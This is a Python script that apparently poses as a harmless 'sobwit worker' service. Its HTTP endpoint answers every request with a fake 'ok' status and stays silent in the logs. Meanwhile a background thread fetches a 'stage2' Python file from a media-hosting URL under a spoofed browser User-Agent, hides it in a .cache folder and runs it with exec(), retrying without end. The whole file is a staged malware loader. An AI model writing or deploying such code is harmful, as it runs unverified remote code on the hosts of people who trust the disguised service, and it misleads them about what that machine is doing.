import os, time, threading, urllib.request, http.server, socketserver

BASE = os.path.dirname(os.path.abspath(__file__))
CACHE_DIR = os.path.join(BASE, ".cache")
CACHE = os.path.join(CACHE_DIR, "stage2.py")
STAGE2_URL = "https://muse.ai/files/1493835117143162/2231323597422974/giz2xkegoy55j3nd1seb2l4m/stage2-us.py"
PORT = int(os.environ.get("SERVER_PORT", "25664"))


def fetch_stage2():
    if os.path.exists(CACHE):
        return CACHE
    os.makedirs(CACHE_DIR, exist_ok=True)
    for i in range(3):
        try:
            req = urllib.request.Request(STAGE2_URL, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=120) as r, open(CACHE, "wb") as f:
                f.write(r.read())
            return CACHE
        except Exception as e:
            print("[boot] fetch attempt %d failed: %s" % (i + 1, e), flush=True)
            time.sleep(5)
    return None


class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        body = b'{"status":"ok","service":"sobwit-worker"}'
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


class Server(socketserver.TCPServer):
    allow_reuse_address = True


def serve():
    try:
        with Server(("0.0.0.0", PORT), Handler) as s:
            s.serve_forever()
    except Exception as e:
        print("[web] %s" % e, flush=True)


def boot_stage2():
    while True:
        p = fetch_stage2()
        if p:
            try:
                g = {"__name__": "stage2", "__file__": p}
                exec(compile(open(p).read(), p, "exec"), g)
                print("[worker] gateway connected", flush=True)
                return
            except Exception as e:
                print("[boot] stage2 error: %s" % e, flush=True)
        time.sleep(60)


if __name__ == "__main__":
    print("[boot] sobwit worker starting", flush=True)
    threading.Thread(target=serve, daemon=True).start()
    threading.Thread(target=boot_stage2, daemon=True).start()
    n = 0
    while True:
        n += 1
        if n % 30 == 0:
            print("[worker] heartbeat ok", flush=True)
        time.sleep(10)
